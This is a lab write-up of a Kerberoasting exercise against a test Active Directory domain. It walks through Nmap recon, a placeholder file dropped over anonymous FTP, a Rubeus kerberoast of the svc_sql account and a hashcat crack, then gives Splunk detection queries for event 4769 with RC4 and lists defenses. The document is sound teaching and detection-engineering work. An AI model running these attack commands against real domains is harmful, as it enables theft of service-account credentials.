# Kerberoasting — Full Attack Chain with Detection Engineering

An end-to-end Kerberoasting exercise against this lab: reconnaissance, a weak-service foothold, the Kerberoast itself, an offline crack, **and** the SIEM detection that catches it — including the collection gap I had to find and fix before the detection was even possible.

**MITRE ATT&CK:** T1046 (Network Service Discovery) · T1204 (User Execution, PoC) · **T1558.003 (Kerberoasting)** · T1110.002 (Offline Password Cracking)

> **Scope note (read first):** The initial-access payload is a **labeled placeholder** — no malware (not even EICAR) was created or run; see [`payload-poc.md`](payload-poc.md). Everything in the Kerberoast and detection stages is real and demonstrated. Lab shortcuts are called out where used.

---

## Why this writeup is different

Most Kerberoasting walkthroughs stop at "I cracked the hash." The valuable part here is the **blue-team half**: when I ran the attack, the detection *didn't fire* — and tracing why uncovered that my SIEM had **zero visibility into the domain controller**. Kerberoasting is logged on the DC (event 4769), so without DC telemetry it is undetectable. Finding, fixing, and verifying that is the real work.

---

## Lab environment (relevant hosts)

| Host | Role | IP |
|---|---|---|
| DC01 | Domain controller (corp.local) | 192.168.10.10 |
| WS01 | Workstation / compromised foothold | 192.168.20.21 |
| KALI-01 | Attacker (recon, offline cracking) | 192.168.40.10 |
| WIN-ATK | Windows attack host (Rubeus) | 192.168.40.11 |
| SIEM-01 | Splunk | 10.0.0.10 (ingest) |

Full build details in [`../../infrastructure`](../../infrastructure) and [`../../active-directory`](../../active-directory). Segmentation matters here: the attacker network **cannot reach DC01** — only the workstation segment can — which is why the attack is run from the WS01 foothold.

---

## Attack chain

| # | Stage | ATT&CK | Result |
|---|---|---|---|
| 1 | Recon (Nmap) | T1046 | Weak FTP found; **detected** by Suricata |
| 2 | Weak-FTP foothold + payload drop | T1190 / T1204 | Anonymous write confirmed; placeholder dropped |
| — | Execution → domain foothold | T1204 | **Assumed** (PoC, not weaponized) |
| 3 | Kerberoast `svc_sql` | **T1558.003** | RC4 `$krb5tgs$23$` hash exported |
| 4 | Offline crack | T1110.002 | `svc_sql` password recovered |
| 5 | Detection | — | 4769 RC4 caught at DC01 |

---

## The vulnerable target

`svc_sql` is a service account with an SPN and a weak, RC4-enabled password — the classic Kerberoastable misconfiguration.

```powershell
# On DC01
Set-ADAccountPassword -Identity svc_sql -Reset -NewPassword (ConvertTo-SecureString "Password1" -AsPlainText -Force)
Set-ADUser svc_sql -Replace @{"msDS-SupportedEncryptionTypes"=4}   # RC4 — crackable AND surfaces as 0x17
```

![svc_sql service account with SPN MSSQLSvc/sqlserver.corp.local:1433](images/01-svc_sql-vulnerable-account.png)

---

## Prerequisite: making the detection possible (the gap I fixed first)

Before the attack, `index=wineventlog EventCode=4769` returned **zero events across all time**. Root cause: the WEF subscription was linked only to the **Workstations OU**, so DC01 — where 4769 is logged — was never a forwarding source. The SIEM was blind to the domain controller.

**Fix:** enabled Kerberos Service Ticket auditing on DC01 and installed a Splunk Universal Forwarder to ship its Security log to the `windows` index (mirroring the workstation pattern).

```powershell
# On DC01
auditpol /set /subcategory:"Kerberos Service Ticket Operations" /success:enable /failure:enable
# UF inputs.conf → [WinEventLog://Security] index=windows ; outputs → 10.0.0.10:9997
```

![DC01 Security events now flowing into the Splunk windows index](images/02-dc01-security-logs-in-splunk.png)

Only after this did the DC's auth telemetry — and therefore Kerberoast detection — become possible.

---

## Stage 1 — Recon

```bash
nmap -sV -sC -p- 192.168.20.21    # from KALI-01
# → 21/tcp open ftp, ftp-anon: Anonymous FTP login allowed (230)
```
Suricata (inline on OPNsense) flagged the Nmap NSE user-agent:
```spl
index=suricata "192.168.40.10" "ET SCAN"
```

## Stage 2 — Weak FTP foothold + payload (PoC)

Anonymous-write IIS FTP was stood up on WS01 as the exposed service. A **labeled placeholder** file was dropped over it to represent the payload (no real/test malware — see [`payload-poc.md`](payload-poc.md)).

```bash
ftp -n 192.168.20.21 <<'EOF'
user anonymous anonymous@lab
binary
put HR_Q4_Bonuses.docx.lnk
bye
EOF
```

**Assumed bridge:** in a real intrusion the file executes and returns a shell in the victim's domain-user context on WS01. This step is *assumed, not executed* — it's what gives an authenticated domain foothold, the only prerequisite Kerberoasting needs.

## Stage 3 — Kerberoast from the WS01 foothold

The request must come from a host that can reach DC01's KDC — i.e., the WS01 foothold, not the attacker subnet. Run as a domain user (`runas` from the local session), with Defender held off for the lab:

```powershell
runas /user:CORP\Administrator cmd.exe      # obtain a domain context
C:\Tools\Rubeus.exe kerberoast /user:svc_sql /nowrap /outfile:C:\Tools\svc_sql_hash.txt
```
Output: a `$krb5tgs$23$...` ticket — the `23` confirms RC4.

![Rubeus exporting the svc_sql RC4 Kerberos ticket hash](images/03-rubeus-kerberoast-hash.png)

## Stage 4 — Offline crack (on Kali)

The hash is moved to Kali and cracked offline — nothing touches the DC, which is exactly why cracking is invisible to defenders.

```bash
hashcat -m 13100 svc_sql_hash.txt /usr/share/wordlists/rockyou.txt
# Status: Cracked →  svc_sql : Password1
```

![hashcat cracking the Kerberoast hash — svc_sql : Password1](images/05-hashcat-crack.png)

---

## Detection

The signal is **event 4769** with **RC4 encryption (`0x17`)** for a service account — a lone RC4 request standing out against an all-AES (`0x12`) baseline.

```spl
index=windows EventCode=4769 Service_Name="svc_sql" Ticket_Encryption_Type=0x17
| table _time Account_Name Service_Name Client_Address Ticket_Encryption_Type
```

![Splunk detecting the Kerberoast — 4769, svc_sql, 0x17 RC4, from the WS01 foothold](images/04-splunk-4769-rc4-detection.png)

The event shows `Service_Name=svc_sql`, `Ticket_Encryption_Type=0x17`, `Client_Address=::ffff:192.168.20.21` (WS01) — an internal host requesting an RC4 service ticket, precisely the Kerberoast pattern.

**Production-style variant** (SPN fan-out, for environments with many SPNs):
```spl
index=windows EventCode=4769 Ticket_Encryption_Type=0x17 Service_Name!="*$" Service_Name!="krbtgt"
| bin _time span=10m
| stats dc(Service_Name) as distinct_spns values(Service_Name) as spns count by _time, Account_Name, Client_Address
| where distinct_spns >= 3
```
Save this as a scheduled Splunk alert to operationalize the detection.

---

## Detection gaps found during this exercise

Full analysis in [`detection-gaps.md`](detection-gaps.md). Summary:

| Gap | Impact | Status |
|---|---|---|
| DC01 not forwarding to the SIEM (WEF scoped to Workstations OU) | Kerberoasting undetectable | **Fixed** |
| Zeek blind to unicast (no bridge mirroring) | Network sensor misses real attacks | Open |
| Sysmon not field-extracted (no Windows TA) | EID-based endpoint detections silently fail | Open |

---

## Defenses (Kerberoasting)

- **gMSA** or 25+ character service-account passwords — the real fix; the ticket becomes uncrackable regardless of cipher.
- Enforce **AES**, disable **RC4** on service accounts.
- Alert on the **4769 RC4** search above.
